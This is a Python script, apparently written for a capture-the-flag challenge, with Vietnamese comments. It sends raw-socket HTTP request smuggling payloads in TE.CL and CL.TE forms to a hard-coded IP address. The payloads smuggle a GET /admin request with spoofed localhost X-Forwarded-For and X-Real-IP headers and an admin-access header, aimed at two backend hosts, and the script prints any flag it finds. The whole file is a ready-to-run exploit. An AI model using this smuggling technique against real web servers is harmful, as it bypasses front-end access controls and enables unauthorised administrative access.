import socket
import time

TARGET_IP = "159.194.199.67"
PORT = 5000

def attack(name, req):
    print(f"\n[*] {name}")
    s = socket.socket()
    s.settimeout(5.0)
    resp = b""
    try:
        s.connect((TARGET_IP, PORT))
        s.sendall(req)
        while True:
            chunk = s.recv(4096)
            if not chunk: break
            resp += chunk
    except Exception as e:
        pass
    
    res = resp.decode(errors='ignore')
    
    # Ưu tiên kiểm tra Cờ đầu tiên
    if "KubSTU" in res:
        print("[🔥🔥🔥] BINGO! CỜ NÈ BẠN ƠI:")
        print("=" * 60)
        for line in res.split("\n"):
            if "KubSTU{" in line:
                print(f"      {line.strip()}")
        print("=" * 60)
        return True
    elif "Restricted" in res:
        print("   [-] Vẫn bị Restricted.")
        print(f"   [!] Dữ liệu đuôi (để check Smuggling): {res[-80:].strip()}")
    elif resp:
        print(f"   [?] Nhận được ({len(resp)} bytes): {res[:100]}...")
    else:
        print("   [-] Không nhận được dữ liệu (Timeout).")
    return False

# Lõi Request chứa siêu quyền lực Admin
# Việc thêm Connection: close sẽ bắt Backend nhả hết dữ liệu rồi mới đóng mạng, tránh bị cắt chữ
smuggled = (
    b"GET /admin HTTP/1.1\r\n"
    b"Host: admin.challenge.local:8081\r\n"
    b"X-Admin-Access: true\r\n"
    b"X-Forwarded-For: 127.0.0.1\r\n"
    b"X-Real-IP: 127.0.0.1\r\n"
    b"Connection: close\r\n\r\n"
)

# Chiến thuật "Tuda Syuda": Thử đâm qua 155, nếu xịt thì đâm ngược lại localhost của 159
backends =[
    (b"http://155.212.217.42:8081/", b"155.212.217.42:8081"),
    (b"http://127.0.0.1:8081/", b"127.0.0.1:8081")
]

for url, host in backends:
    # --- 1. Kỹ thuật TE.CL ---
    chunk_hex = hex(len(smuggled))[2:].encode()
    tecl_body = chunk_hex + b"\r\n" + smuggled + b"0\r\n\r\n"
    cl_len = len(chunk_hex) + 2 
    
    tecl_req = (
        b"POST " + url + b" HTTP/1.1\r\n"
        b"Host: " + host + b"\r\n"
        b"Content-Length: " + str(cl_len).encode() + b"\r\n"
        b"Transfer-Encoding: chunked\r\n\r\n"
    ) + tecl_body
    
    if attack(f"TE.CL đâm xuyên {url.decode()}", tecl_req):
        break
        
    time.sleep(1)
    
    # --- 2. Kỹ thuật CL.TE ---
    clte_body = b"0\r\n\r\n" + smuggled
    clte_req = (
        b"POST " + url + b" HTTP/1.1\r\n"
        b"Host: " + host + b"\r\n"
        b"Content-Length: " + str(len(clte_body)).encode() + b"\r\n"
        b"Transfer-Encoding: chunked\r\n\r\n"
    ) + clte_body
    
    if attack(f"CL.TE đâm xuyên {url.decode()}", clte_req):
        break
        
    time.sleep(1)